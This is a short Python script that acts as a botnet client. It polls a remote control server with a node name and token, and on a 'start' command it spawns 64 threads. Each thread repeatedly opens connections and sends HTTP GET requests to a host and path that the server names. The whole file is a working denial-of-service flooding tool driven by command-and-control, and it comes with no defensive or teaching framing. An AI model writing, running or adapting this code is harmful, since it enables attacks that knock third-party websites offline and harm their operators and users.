import json, socket, threading, time, urllib.parse, urllib.request

CONTROL = "https://ctl.example.net"
NODE = "n-22"
TOKEN = "k3y-2026"

def poll():
    url = f"{CONTROL}/poll?node={urllib.parse.quote(NODE)}&token={urllib.parse.quote(TOKEN)}"
    with urllib.request.urlopen(url, timeout=8) as r:
        return json.loads(r.read().decode())

def worker(host, path):
    while True:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((host, 80))
        s.sendall(("GET " + path + " HTTP/1.1\r\nHost: " + host + "\r\n\r\n").encode())
        s.recv(4096)
        s.close()

while True:
    job = poll()
    if job.get("action") == "start":
        for _ in range(64):
            threading.Thread(target=worker, args=(job["host"], job["path"]), daemon=True).start()
    time.sleep(5)
